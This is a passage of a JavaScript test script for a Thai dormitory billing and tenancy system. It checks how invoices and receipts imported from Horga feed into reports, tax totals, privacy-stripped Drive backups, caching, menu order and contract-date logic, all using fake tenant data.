    return insertRow_(SHEETS.BILL_INVOICES, { id, month, room, tenant: 'ผู้เช่าระบบใหม่ ' + room, status, docNo: status === 'ร่าง' ? '' : 'INV' + month.replace('-', '') + '9' + id.slice(-4).padStart(5, '0'),
      issueDate: month + '-01', dueDate: month + '-10', lines: JSON.stringify(lines), extras: '[]', note: '', subtotal: tot, roundAdjust: 0, total: tot, issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' });
  };
  const hinv = (docNo, room, o) => Object.assign({ docNo, date: '2037-03-03', room, customer: 'ลูกค้า Horga ' + room, lines: [{ label: 'ค่าเช่าห้อง', satang: 300000 }, { label: 'ค่าไฟฟ้า', satang: 50000 }, { label: 'ค่าน้ำ', satang: 10000 }],
    totalSatang: 360000, vatSatang: 0, netSatang: 360000, horgaStatus: 'ค้างชำระ', elecPrev: '100', elecCur: '150' }, o || {});
  // ระบบใหม่: 111 ออกแล้ว (บังบิล Horga) · 214 ยกเลิก (ไม่บัง) · 215 ร่าง (ไม่บัง)
  mkNew('BI-k0001', '111', '2037-03', 'ออกแล้ว', [L('rent', 'rent', 'ค่าเช่า', 280000), L('elec', 'elec', 'ค่าไฟ', 20000, { meter: { units: 10 } })]);   // 300000
  mkNew('BI-k0002', '214', '2037-03', 'ยกเลิก', [L('rent', 'rent', 'ค่าเช่า', 111111)]);
  mkNew('BI-k0003', '215', '2037-03', 'ร่าง', [L('rent', 'rent', 'ค่าเช่า', 222222)]);
  const imp = hs('horga.import', { kind: 'invoices', rows: [
    hinv('INV203703000001', '111', { lines: [{ label: 'ค่าเช่าห้อง', satang: 999900 }, { label: 'ค่าไฟฟ้า', satang: 99900 }], netSatang: 1099800, totalSatang: 1099800 }),       // ถูกบัง
    hinv('INV203703000002', '112'),                                                                                                                                      // ค้าง
    hinv('INV203703000003', '114', { horgaStatus: 'ชำระเงินแล้ว', lines: [{ label: 'ค่าเช่าห้อง', satang: 300000 }, { label: 'ส่วนลดโปรโมชั่น', satang: -20000 }, { label: 'ค่าบริการเครื่องซักผ้า', satang: 5000 }], totalSatang: 285000, netSatang: 285000, elecCur: '' }),
    hinv('INV203703000004', '115', { horgaStatus: 'แก้ไขบิล' }),
    hinv('INV203703000005', '214', { lines: [{ label: 'ค่าเช่าห้อง', satang: 250000 }], totalSatang: 250000, netSatang: 250000, elecCur: '' }),
    hinv('INV203703000006', '215', { lines: [{ label: 'ค่าเช่าห้อง', satang: 200000 }], totalSatang: 200000, netSatang: 200000, elecCur: '' }),
    hinv('INV202503000007', '211', { date: '2025-03-03', horgaStatus: 'ค้างชำระ' }),
    hinv('INV203703000008', '212', { elecPrev: 'x', elecCur: '' })] }).data;
  check('เตรียมข้อมูล Horga: เพิ่ม 8', imp.added, 8);

  const iv = hs('billReport.invoices', { month: '2037-03' }).data;
  const R = room => iv.rows.filter(r => r.room === room)[0];
  check('แถวในรายงาน: 111 ใช้ของระบบใหม่ · 114 · 112 · 212 · 214(ยกเลิกไม่บัง) · 215(ร่างไม่บัง) · ไม่มี 115 (แก้ไขบิล)', iv.rows.map(r => [r.room, r.docNo, r.source || 'new']),
    [['111', 'INV203703900001', 'new'], ['112', 'INV203703000002', 'horga'], ['114', 'INV203703000003', 'horga'], ['212', 'INV203703000008', 'horga'], ['214', 'INV203703000005', 'horga'], ['215', 'INV203703000006', 'horga']]);
  check('ไม่นับซ้ำ: 111 เป็นของระบบใหม่ 300000 (ไม่ใช่ 1099800)', R('111').total, 300000);
  check('ยอดรวมท้ายตาราง = ระบบใหม่ 300000 + Horga (360000+285000+360000+250000+200000)', [iv.totals.total, iv.rows.reduce((a, r) => a + r.total, 0)], [1755000, 1755000]);
  check('บรรทัดส่วนลดติดลบรวมถูก: คอลัมน์ทั้งหมดรวม = ยอดรวม (ไม่มีปัดเศษ)', [Object.keys(iv.totals.cells).reduce((a, k) => a + iv.totals.cells[k], 0), iv.columns.some(c => c.key === 'round')], [1755000, false]);
  check('คอลัมน์: ชื่อ Horga ที่รู้จักเข้าคอลัมน์มาตรฐาน · อื่น ๆ คอลัมน์ของตัวเอง', iv.columns.map(c => c.label).filter(l => ['ค่าเช่าห้อง', 'ค่าไฟฟ้า', 'ค่าน้ำประปา', 'ส่วนลดโปรโมชั่น', 'ค่าบริการเครื่องซักผ้า'].indexOf(l) >= 0), ['ค่าเช่าห้อง', 'ค่าไฟฟ้า', 'ค่าน้ำประปา', 'ส่วนลดโปรโมชั่น', 'ค่าบริการเครื่องซักผ้า']);
  check('ส่วนลดติดลบของ 114 = -20000', R('114').cells['other:horga:ส่วนลดโปรโมชั่น'], -20000);
  check('จ่าย/ค้าง: ค้าง (บิล Horga) = ค้างทั้งใบ · ชำระแล้ว (Horga) = จ่ายครบ', [R('112').paid, R('112').due, R('112').status, R('114').paid, R('114').due, R('114').status], [0, 360000, 'ค้าง (บิล Horga)', 285000, 0, 'ชำระแล้ว (Horga)']);
  check('รวมรับแล้ว/ค้างท้ายตาราง ตรงผลรวมแถว', [iv.totals.paid, iv.totals.due], [285000, 300000 + 360000 + 360000 + 250000 + 200000]);
  const old = hs('billReport.invoices', { month: '2025-03' }).data;
  check('ค้างชำระของเดือนก่อน 2026 = จ่ายแล้ว (นำเข้า) → ค้าง 0', [old.rows.map(r => [r.room, r.status, r.paid, r.due])], [[['211', 'จ่ายแล้ว (นำเข้า)', 360000, 0]]]);
  check('เปลี่ยนสถานะ Horga แล้วรายงานตามทันที (นำเข้าซ้ำ ชำระเงินแล้ว)', (hs('horga.import', { kind: 'invoices', rows: [hinv('INV203703000002', '112', { horgaStatus: 'ชำระเงินแล้ว' })] }), hs('billReport.invoices', { month: '2037-03' }).data.rows.filter(r => r.room === '112')[0].due), 0);

  // ---- ค่าน้ำ-ค่าไฟ: เดือนใช้งาน 2037-02 ----
  const ut = hs('billReport.utility', { month: '2037-02' }).data;
  const U = ut.months.filter(m => m.month === '2037-02')[0];
  check('ค่าน้ำ-ไฟ: ไฟที่เก็บ = ระบบใหม่ 111 (20000) + Horga 112,212 (50000 × 2) · 111 ของ Horga ไม่นับ · หน่วยจากเลขมิเตอร์ (212 เลขเสีย = ไม่มีหน่วย)', [U.elec.collected, U.elec.units, U.water.collected], [20000 + 100000, 10 + 50, 20000]);
  check('ค่าน้ำ-ไฟ: ไม่มีบิลการไฟฟ้า → nobill · ไม่พัง (เลขมิเตอร์ไม่ครบ 212)', [U.elec.state, U.water.state], ['nobill', 'nobill']);
  insertRow_(SHEETS.BILL_UTILITIES, { id: 'BU-k1', month: '2037-02', kind: 'ไฟ', total: 1000, units: 60 });
  check('มีบิลการไฟฟ้า 1,000 บาท เทียบยอดที่เก็บ 1,200 บาท → เก็บเกิน', [hs('billReport.utility', { month: '2037-02' }).data.months.filter(m => m.month === '2037-02')[0].elec].map(e => [e.bill, e.diff, e.state]), [[100000, -20000, 'over']]);

  // ---- ภาษี: อิงใบเสร็จของระบบใหม่เท่านั้น → ประวัติ Horga ไม่เข้า ไม่นับซ้ำ ----
  const tx = hs('billReport.tax', { year: '2037' }).data;
  check('ภาษี: บิล Horga (ใบแจ้งหนี้) ไม่ใช่รายได้ — ยังไม่มีใบเสร็จ ปี 2037 ว่าง', [tx.empty, tx.full.total], [true, 0]);
  const rcp = (docNo, o) => Object.assign({ docNo, date: '2037-03-05', room: '112', customer: 'ลูกค้า Horga', lines: [{ label: 'รับชำระเงิน', satang: 200000 }], totalSatang: 200000, vatSatang: 0, netSatang: 200000, horgaStatus: 'ชำระเงินแล้ว' }, o || {});
  hs('horga.import', { kind: 'receipts', rows: [rcp('RC203703000001'), rcp('RC203704000002', { date: '2037-04-05', netSatang: 150000, totalSatang: 150000 }), rcp('RC203703000003', { horgaStatus: 'ยกเลิกการชำระเงิน', netSatang: 777700, totalSatang: 777700 }),
    rcp('RD203703000004', { netSatang: 500000, totalSatang: 500000 }), rcp('RI203703000005', { netSatang: 1000, totalSatang: 1000 }), rcp('RO203703000006', { netSatang: 2000, totalSatang: 2000 }), rcp('RB203703000007', { netSatang: 3000, totalSatang: 3000 }),
    rcp('RC203603000008', { date: '2036-12-31', netSatang: 999 })] });
  const tx2 = hs('billReport.tax', { year: '2037' }).data;
  check('ภาษี: RC ของ Horga นับเป็นรายได้ตามวันที่ในใบ (ไม่นับยกเลิก/RD/ปีอื่น) · กลุ่มแยก "ใบเสร็จจาก Horga"', [tx2.empty, tx2.groups, tx2.months[2].groups['ใบเสร็จจาก Horga'], tx2.months[3].groups['ใบเสร็จจาก Horga'], tx2.full.total], [false, ['ใบเสร็จจาก Horga'], 200000, 150000, 350000]);
  check('ภาษี: รวมเข้ายอดนับเกณฑ์ VAT', [tx2.vat.counted, tx2.countedGroups.indexOf('ใบเสร็จจาก Horga') >= 0], [350000, true]);
  check('ภาษี: RI/RO/RB ไม่นับ แต่แสดงยอดแยก (RD ไม่อยู่ในรายการ)', [Object.keys(tx2.horgaExcluded.byPrefix).sort().map(k => k + tx2.horgaExcluded.byPrefix[k]), tx2.horgaExcluded.total, tx2.horgaExcluded.months[2], tx2.full.total], [['RB3000', 'RI1000', 'RO2000'], 6000, 6000, 350000]);
  check('ภาษี: ใบเสร็จปีก่อน (2036) ไม่เข้าปี 2037 แต่เข้าปี 2036', hs('billReport.tax', { year: '2036' }).data.full.total >= 999, true);

  const cash = hs('billReport.cash', { month: '2037-03' }).data;
  check('เงินสดรายวัน: Finance เท่านั้น (ไม่มีใบเสร็จ Horga)', cash.empty, true);
  check('รายงานอ่านอย่างเดียว: ไม่เขียนตาราง Horga/บิล', [readRows_(SHEETS.HORGA_INVOICES).length, readRows_(SHEETS.BILL_INVOICES).filter(r => r.docNo.indexOf('INV2037') === 0).length >= 1], [readRows_(SHEETS.HORGA_INVOICES).length, true]);
}
onCloudflare_ = _cfHost;

console.log('\n── 1f-6. รอบตรวจสุดท้าย: ภาษีแยกค่าเช่า · สำรอง Drive ไม่มีข้อมูลส่วนบุคคล · cache เลขสูงสุด ──');
onCloudflare_ = () => true;
{
  const hs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const RENT = 'ค่าเช่าจาก Horga (ยกเว้น VAT · ไม่นับ)', HG = 'ใบเสร็จจาก Horga';
  const tagOpts = fieldOptions_(SHEETS.BILL_SERVICES, 'taxTag');
  const rc = (docNo, lines, o) => { const t = lines.reduce((a, l) => a + l.satang, 0); return Object.assign({ docNo, date: '2038-05-05', room: '112', customer: 'ลูกค้า Horga', lines, totalSatang: t, vatSatang: 0, netSatang: t, horgaStatus: 'ชำระเงินแล้ว' }, o || {}); };

  // ---- 1. ภาษี: ค่าเช่าใน RC ของ Horga ไม่นับเข้าเกณฑ์ ----
  hs('horga.import', { kind: 'receipts', rows: [
    rc('RC203805000001', [{ label: 'ค่าเช่าห้อง', satang: 300000 }, { label: 'ค่าไฟฟ้า', satang: 50000 }, { label: 'ค่าน้ำ', satang: 10000 }, { label: 'ค่าเฟอร์นิเจอร์', satang: 40000 }]),
    rc('RC203805000002', [{ label: 'ค่าเช่าห้อง', satang: 250000 }]),                                                // ค่าเช่าล้วน → ไม่นับ
    rc('RC203805000003', [{ label: 'รับชำระเงิน', satang: 20000 }]),                                                  // ชื่อรายการที่ไม่รู้จัก → นับไว้ก่อน
    rc('RC203805000004', [], { netSatang: 70000, totalSatang: 70000 }),                                               // ไม่มีรายการ → นับไว้ก่อน
    rc('RC203805000005', [{ label: 'ค่าเช่าห้อง', satang: 900000 }], { horgaStatus: 'ยกเลิกการชำระเงิน' })] });      // ยกเลิก → ไม่เข้าเลย
  const tx = hs('billReport.tax', { year: '2038' }).data, g = tx.months[4].groups;
  check('ภาษี Horga: ค่าเช่าแยกกลุ่ม "ไม่นับ" = 300000 + 250000 (ยกเลิกไม่เข้า)', [g[RENT], tx.groups.indexOf(RENT) >= 0, tx.countedGroups.indexOf(RENT)], [550000, true, -1]);
  check('ภาษี Horga: ไฟ+น้ำ (ป้ายสาธารณูปโภค) · เฟอร์ฯ (ค่าบริการ) แบ่งตามป้ายเดียวกับระบบใหม่', [g[tagOpts[1]], g[tagOpts[0]]], [60000, 40000]);
  check('ภาษี Horga: รายการไม่รู้จัก/ไม่มีรายการ นับไว้ในกลุ่มใบเสร็จจาก Horga', g[HG], 90000);
  check('ภาษี Horga: ยอดนับเกณฑ์ VAT = เฉพาะที่ไม่ใช่ค่าเช่า (60000+40000+90000) · รวมทั้งหมดรวมค่าเช่า', [tx.vat.counted, tx.full.total], [190000, 740000]);
  check('ภาษี Horga: เรียงคอลัมน์ ค่าเช่า Horga ต่อท้ายป้ายภาษีก่อนกลุ่ม Horga', tx.groups.indexOf(RENT) < tx.groups.indexOf(HG), true);

  // ---- 2. สำรอง: ข้อมูลส่วนบุคคลของ HorgaTenants อยู่ Cloudflare เท่านั้น ----
  const priv = ['name', 'nickname', 'phone', 'birthDate', 'nationality', 'idCard', 'address', 'email', 'facebook', 'lineId', 'workplace', 'faculty', 'department', 'yearPosition', 'studentId', 'emergencyName', 'emergencyRelation', 'emergencyPhone', 'vehicles', 'keycard', 'note'];
  const ten = { room: '513', startDate: '2039-01-01', endDate: '2039-12-31', contractMonths: 12, name: 'ผู้เช่า ทดสอบสำรอง', nickname: 'สำรอง', phone: '0899999993', birthDate: '2012-01-02', nationality: 'ไทย', idCard: '1111111111111', address: 'ที่อยู่สมมติ',
    email: 'backup.test@example.invalid', facebook: 'fb.bk', lineId: 'bk_line', workplace: 'มหาวิทยาลัยสมมติ', faculty: 'ก', department: 'ข', yearPosition: 'ปี 1', studentId: 'S1', emergencyName: 'ผู้ติดต่อ', emergencyRelation: 'บิดา', emergencyPhone: '0818888883', vehicles: [{ plate: 'ขค 9' }], keycard: 'KC9', note: 'หมายเหตุสมมติ' };
  hs('horga.import', { kind: 'tenants', rows: [ten] });
  hs('horga.import', { kind: 'deposits', rows: [{ room: '513', startDate: '2039-01-01', tenantName: 'x', endDate: '2039-12-31', tenancyStatus: 'เช่าอยู่', depositSatang: 600000, depositDate: '2039-01-01', depositDocNo: 'RD203901000009', depositPaidSatang: 600000, refundSatang: null, forfeitSatang: null, moveOutDate: '', note: '' }] });
  const drive = billBackupDump_(), dt = drive.sheets[SHEETS.HORGA_TENANTS].filter(r => r.id === '513|2039-01-01')[0];
  check('สำรองลง Drive: แถว HorgaTenants ไม่มีช่องส่วนบุคคลสักช่อง', [!!dt, priv.filter(k => k in dt)], [true, []]);
  check('สำรองลง Drive: ยังมีห้อง/วันที่สัญญา/เงินประกัน', [dt.room, dt.startDate, dt.endDate, dt.contractMonths, dt.depositSatang, dt.depositDocNo, dt.depositPaidSatang, dt.tenancyStatus], ['513', '2039-01-01', '2039-12-31', 12, 600000, 'RD203901000009', 600000, 'เช่าอยู่']);
  check('สำรองลง Drive: ไม่มีข้อความส่วนตัวหลุดที่ไหนในไฟล์ (ชื่อ/บัตร/เบอร์/อีเมล)', ['ผู้เช่า ทดสอบสำรอง', '1111111111111', '0899999993', 'backup.test@example.invalid', 'ที่อยู่สมมติ'].map(s => JSON.stringify(drive).indexOf(s) >= 0), [false, false, false, false, false]);
  check('ไฟล์ Drive ระบุว่าตัดช่องส่วนบุคคล', drive.privacy[SHEETS.HORGA_TENANTS], 'stripped');
  const local = exportAll_(), lt = local.sheets[SHEETS.HORGA_TENANTS].filter(r => r.id === '513|2039-01-01')[0];
  check('ไฟล์ดาวน์โหลดของผู้ดูแล (exportAll_) เก็บครบทุกช่อง', [lt.name, lt.idCard, lt.phone, lt.address, lt.note, 'privacy' in local], ['ผู้เช่า ทดสอบสำรอง', '1111111111111', '0899999993', 'ที่อยู่สมมติ', 'หมายเหตุสมมติ', false]);
  // กู้จากไฟล์ Drive (ตัดช่องแล้ว) แบบแทนที่ → ข้อมูลส่วนบุคคลเดิมต้องไม่หาย · เงินประกันตามไฟล์
  const before = readRows_(SHEETS.HORGA_TENANTS).filter(r => r.id === '513|2039-01-01')[0];
  const mini = { sheets: { [SHEETS.HORGA_TENANTS]: drive.sheets[SHEETS.HORGA_TENANTS].map(r => r.id === '513|2039-01-01' ? Object.assign({}, r, { depositPaidSatang: 123400 }) : r) }, privacy: drive.privacy };
  importAll_({ data: mini, mode: 'replace' });
  const after = readRows_(SHEETS.HORGA_TENANTS).filter(r => r.id === '513|2039-01-01')[0];
  check('กู้จากไฟล์ Drive (แทนที่): ข้อมูลส่วนบุคคลไม่หาย · ยอดประกันตามไฟล์', [priv.every(k => String(after[k]) === String(before[k])), after.depositPaidSatang, after.name], [true, 123400, 'ผู้เช่า ทดสอบสำรอง']);
  // ไฟล์เต็ม (ดาวน์โหลด) กู้แบบแทนที่ = ตามไฟล์ทุกช่อง (ไม่ผ่านตัวรักษา)
  const full = { sheets: { [SHEETS.HORGA_TENANTS]: local.sheets[SHEETS.HORGA_TENANTS].map(r => r.id === '513|2039-01-01' ? Object.assign({}, r, { nickname: 'จากไฟล์เต็ม' }) : r) } };
  importAll_({ data: full, mode: 'replace' });
  check('กู้จากไฟล์ดาวน์โหลดเต็ม (แทนที่): ตามไฟล์', readRows_(SHEETS.HORGA_TENANTS).filter(r => r.id === '513|2039-01-01')[0].nickname, 'จากไฟล์เต็ม');

  // ---- 3. cache เลขสูงสุด: อ่านตารางครั้งเดียวต่อรอบ · ล้างเมื่อมีแถวใหม่/นำเข้า ----
  horgaSeqReset_();
  const origRows = readRows_; let reads = 0;
  readRows_ = (n) => { if (n === SHEETS.HORGA_INVOICES) reads++; return origRows(n); };
  const m0 = horgaMaxSeq_('invoices', '2040-02');
  for (let i = 0; i < 24; i++) horgaMaxSeq_('invoices', '2040-02');
  const readsAfter25 = reads;
  readRows_ = origRows;
  check('horgaMaxSeq_: เรียก 25 ครั้ง (ออกบิลทั้งตึก) อ่านตาราง Horga ครั้งเดียว', [m0, readsAfter25], [0, 1]);
  hs('horga.import', { kind: 'invoices', rows: [{ docNo: 'INV204002000007', date: '2040-02-03', room: '114', customer: 'ก', lines: [{ label: 'ค่าเช่าห้อง', satang: 100 }], totalSatang: 100, vatSatang: 0, netSatang: 100, horgaStatus: 'ค้างชำระ', elecPrev: '', elecCur: '' }] });
  check('หลังนำเข้าเลขใหม่ ค่าสูงสุดอัปเดตทันที (ไม่ค้างค่าเก่า)', horgaMaxSeq_('invoices', '2040-02'), 7);
  insertRow_(SHEETS.HORGA_INVOICES, Object.assign({}, readRows_(SHEETS.HORGA_INVOICES).filter(r => r.docNo === 'INV204002000007')[0], { docNo: 'INV204002000012' }));
  check('แถวใหม่ที่ถูกเพิ่มตรง ๆ (จำนวนแถวเปลี่ยน) → cache ไม่ค้าง', horgaMaxSeq_('invoices', '2040-02'), 12);
}
onCloudflare_ = _cfHost;

console.log('\n── 1f+. หน้าตาเหมือน Horga: ชื่อเมนู/แท็บ ──');
{
  const ui = n => fs.readFileSync(path.join(SRC, 'ui', n), 'utf8');
  const app = ui('App.html'), rent = ui('Rent.html'), pay = ui('Payments.html'), bs = ui('BillSettings.html');
  check('เมนูหลัก: บิลค่าเช่า · จ่ายบิล · ตั้งค่าหอพัก', ['บิลค่าเช่า', 'จ่ายบิล', 'ตั้งค่าหอพัก'].map(t => app.indexOf("label:'" + t + "'") >= 0), [true, true, true]);
  check('เมนูเว็บบิลค่าเช่าเรียง ผังห้อง · จดมิเตอร์ · บิลค่าเช่า · จ่ายบิล · ตั้งค่าหอพัก', ['rooms', 'meters', 'invoices', 'payments', 'billSettings'].map(id => rent.indexOf("id:'" + id + "'")).every((x, i, a) => x >= 0 && (i === 0 || x > a[i - 1])), true);
  check('หน้าจ่ายบิลเปิดมาที่แท็บค้างชำระ', /var PY = \{ tab: 'due'/.test(pay), true);
  check('หน้าจ่ายบิลเรียงแท็บ ค้างชำระ · รับชำระ · รอตรวจ · ใบเสร็จ', /\['due', 'ค้างชำระ'\], \['pay', 'รับชำระ'\], \['pend', 'รอตรวจ'[^\]]*\], \['rcpt', 'ใบเสร็จ'\]/.test(pay), true);
  const order = [...bs.matchAll(/\{ id:'(\w+)', +label:'([^']+)' \}/g)].map(m => m[2]);
  check('ตั้งค่าหอพัก: ลำดับแท็บ', order, ['ข้อมูลหอพัก', 'บิล', 'ค่าน้ำ-ค่าไฟ', 'ค่าเช่าห้อง', 'ค่าบริการ-ส่วนลด', 'ค่าปรับ', 'บัญชีธนาคาร', 'บิลไฟ-ประปา']);
}

console.log('\n── 2a. ผู้เช่า/การเข้าพัก: ตาราง · สิทธิ์ · ย้ายข้อมูล · ผูกบิล · ปิดบังข้อมูล ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.HORGA_TENANTS, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');

  // ---- ตาราง/ค่าตั้ง ----
  check('Tenants/Tenancies อยู่ใน BILL_SHEETS · ไม่ซิงก์', [BILL_SHEETS.indexOf('Tenants') >= 0, BILL_SHEETS.indexOf('Tenancies') >= 0, syncable_('Tenants'), syncable_('Tenancies')], [true, true, false, false]);
  check('schema: Tenants ไม่มีช่องรูปบัตร · Tenancies มีช่องตามสเปก · คอลัมน์ผูกบิลต่อท้ายตารางเดิม', [
    SCHEMA.Tenants.map(c => c.key).filter(k => /photo|image|picture/i.test(k)), ['room', 'tenantId', 'coTenantIds', 'status', 'contractMonths', 'contractEnd', 'depositSatang', 'terms', 'history'].every(k => SCHEMA.Tenancies.some(c => c.key === k)),
    SCHEMA.BillInvoices[SCHEMA.BillInvoices.length - 1].key, SCHEMA.BillPayments[SCHEMA.BillPayments.length - 1].key], [[], true, 'tenancyId', 'payerTenancyId']);
  check('ค่าตั้ง tenancy_expiry_warn_days เริ่มต้น 60 · แก้ได้จากค่าตั้งหอพัก · ค่าผิดปฏิเสธ', [billBuildingValues_().tenancy_expiry_warn_days, as('billBuilding.save', { values: { tenancy_expiry_warn_days: '45' } }).ok, tenancyWarnDays_(), as('billBuilding.save', { values: { tenancy_expiry_warn_days: 'abc' } }).ok, as('billBuilding.save', { values: { tenancy_expiry_warn_days: '-1' } }).ok], ['60', true, 45, false, false]);
  as('billBuilding.save', { values: { tenancy_expiry_warn_days: '60' } });

  // ---- วันที่: สิ้นสุดสัญญา (สิ้นเดือน/ปีอธิกสุรทิน) ----
  check('วันสิ้นสุดสัญญา: 15 ม.ค. + 12 เดือน = 14 ม.ค. ปีถัดไป · วันที่ 1 → สิ้นเดือน', [tenContractEnd_('2026-01-15', 12), tenContractEnd_('2026-01-01', 12), tenContractEnd_('2026-12-01', 1), tenContractEnd_('2026-12-15', 1)], ['2027-01-14', '2026-12-31', '2026-12-31', '2027-01-14']);
  check('วันสิ้นสุดสัญญา: ปลายเดือน/29 ก.พ. ไม่ล้นเดือนปลายทาง', [tenContractEnd_('2026-01-31', 1), tenContractEnd_('2024-01-31', 1), tenContractEnd_('2024-02-29', 12), tenContractEnd_('2026-03-31', 1), tenContractEnd_('2026-01-31', 0)], ['2026-02-28', '2024-02-29', '2025-02-28', '2026-04-30', '']);
  check('บวกวัน: ข้ามสิ้นเดือน/ปีอธิกสุรทิน', [tenAddDays_('2024-02-28', 1), tenAddDays_('2023-02-28', 1), tenAddDays_('2023-12-31', 1), tenAddDays_('2024-03-01', -1)], ['2024-02-29', '2023-03-01', '2024-01-01', '2024-02-29']);
  const st = (end, status) => tenancyContractStatus_({ status: status || 'active', contractEnd: end }, '2026-12-06', 60);
  check('สถานะสัญญา 4 แบบ (+ จบแล้วไม่มีสถานะ) · ขอบ ≤ 60 วัน', [st('2027-06-06'), st('2027-01-20'), st('2026-12-01'), st(''), st('2027-02-04'), st('2027-02-05'), st('2026-12-06'), st('2026-12-05'), st('2027-01-20', 'ended')],
    ['ยังไม่หมดสัญญา', 'ใกล้หมดสัญญา', 'หมดสัญญาแล้ว', 'ไม่มีวันสิ้นสุด', 'ใกล้หมดสัญญา', 'ยังไม่หมดสัญญา', 'ใกล้หมดสัญญา', 'หมดสัญญาแล้ว', '']);
  check('สถานะสัญญาตามจำนวนวันที่ตั้ง (30 วัน: อีก 45 วัน ยังไม่เตือน)', [tenancyContractStatus_({ status: 'active', contractEnd: '2027-01-20' }, '2026-12-06', 30), tenancyContractStatus_({ status: 'active', contractEnd: '2027-01-20' }, '2026-12-06', 45)], ['ยังไม่หมดสัญญา', 'ใกล้หมดสัญญา']);

  // ---- สิทธิ์ ----
  const verbs = ['tenancy.renew', 'tenancy.addCo', 'tenancy.end', 'tenancy.remove', 'tenancy.migrateApply', 'tenancy.syncRoom', 'tenant.save', 'tenancy.save'];
  check('คำสั่งเขียนใหม่เป็น WRITE + MUTATING ทั้งหมด · คำสั่งอ่านไม่ใช่', [verbs.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a)).every(Boolean), ['tenant.list', 'tenant.get', 'tenancy.listRoom', 'tenancy.migratePreview'].map(a => WRITE_ACTIONS.test(a) || MUTATING_ACTIONS.test(a))],
    [true, [false, false, false, false]]);
  check('ADMIN_ONLY: end/remove/migrate*/syncRoom · ไม่ใช่ list/get/save/renew/addCo', ['tenancy.end', 'tenancy.remove', 'tenancy.migratePreview', 'tenancy.migrateApply', 'tenancy.syncRoom'].map(a => ADMIN_ONLY_ACTIONS.test(a)).concat(['tenant.list', 'tenant.get', 'tenancy.listRoom', 'tenant.save', 'tenancy.save', 'tenancy.renew', 'tenancy.addCo'].map(a => ADMIN_ONLY_ACTIONS.test(a))),
    [true, true, true, true, true, false, false, false, false, false, false, false]);
  check('คำสั่งผู้เช่าใช้ไม่ได้นอก Cloudflare (requireBillHost_)', (() => { onCloudflare_ = _cfHost; const r = [as('tenant.list').ok, as('tenancy.migratePreview').ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ข้อมูลตัวอย่าง (ปลอม): ห้อง 111 คนเดิม · 112 เปลี่ยนผู้เช่ากลางทาง · 114 ไม่มี Horga · 115 Horga ซ้อน · 211 ว่าง · 212 ชื่อไม่ตรง ----
  const setRoom = (room, o) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, o)); };
  const T = { r111: 'ผู้เช่า หนึ่ง ทดสอบ', r112old: 'ผู้เช่า เก่า ทดสอบ', r112new: 'ผู้เช่า ใหม่ ทดสอบ', r114: 'ผู้เช่า สี่ ทดสอบ', r115a: 'ผู้เช่า ซ้อน ก', r115b: 'ผู้เช่า ซ้อน ข', r211: 'ผู้เช่า เก่า สอง', r212room: 'ชื่อในทะเบียนห้อง', r212h: 'ชื่อ ใน Horga ลับ' };
  readRows_(SHEETS.ROOMS).forEach(r => updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })));
  setRoom('111', { status: 'มีผู้เช่า', tenant: T.r111, phone: '0800000111', moveIn: '2026-03-01' });
  setRoom('112', { status: 'มีผู้เช่า', tenant: T.r112old, phone: '0800000112' });
  setRoom('114', { status: 'มีผู้เช่า', tenant: T.r114, phone: '0800000114', moveIn: '2026-04-01' });
  setRoom('115', { status: 'มีผู้เช่า', tenant: T.r115a, phone: '0800000115' });
  setRoom('211', { status: 'ว่าง', tenant: '', phone: '' });
  setRoom('212', { status: 'มีผู้เช่า', tenant: T.r212room, phone: '' });
  setRoom('511', { status: 'ว่าง', tenant: '', phone: '' });
  ['111', '112', '114', '115', '211', '212', '511'].forEach(r => as('billRoom.save', { rooms: [r], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } }));
  let seq = 8000;
  const inv = (id, room, month, tenant, total, status) => insertRow_(SHEETS.BILL_INVOICES, { id, month, room, tenant, status: status || 'ออกแล้ว', docNo: 'INV' + month.replace('-', '') + String(++seq).padStart(6, '0'), issueDate: month + '-01', dueDate: month + '-10', lines: '[]', extras: '[]', note: '', subtotal: total, roundAdjust: 0, total, issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' });
  const pay = (room, amount, payDate, extra) => as('billPay.record', Object.assign({ room, payDate, amount, channel: 'เงินสด', confirm: true }, extra || {}));
  const hor = (room, start, o) => insertRow_(SHEETS.HORGA_TENANTS, Object.assign({ id: room + '|' + start, room, startDate: start, endDate: '', contractMonths: 12, name: '', nickname: '', phone: '', idCard: '', address: '', email: '', lineId: '', emergencyName: '', depositSatang: null, depositDocNo: '', moveOutDate: '', tenancyStatus: 'เช่าอยู่', inCurrentList: false }, o));
  const SECRET = { idCard: '3333333333333', phone: '0877770001', address: 'ที่อยู่ปลอม 2a', email: 'tenancy2a@example.invalid', lineId: 'ten2a_line', emergencyName: 'ผู้ติดต่อปลอม 2a' };
  hor('112', '2025-08-01', { endDate: '2026-09-30', name: T.r112old, moveOutDate: '2026-09-30', tenancyStatus: 'ย้ายออก', depositSatang: 300000, depositDocNo: 'RD202508000001' });
  hor('112', '2026-10-01', { endDate: '2027-09-30', name: T.r112new, inCurrentList: true, nickname: 'ใหม่', depositSatang: 320000 });
  hor('115', '2025-01-01', { endDate: '2025-12-31', name: T.r115a, inCurrentList: true });
  hor('115', '2026-02-01', { endDate: '2027-01-31', name: T.r115b, inCurrentList: true });
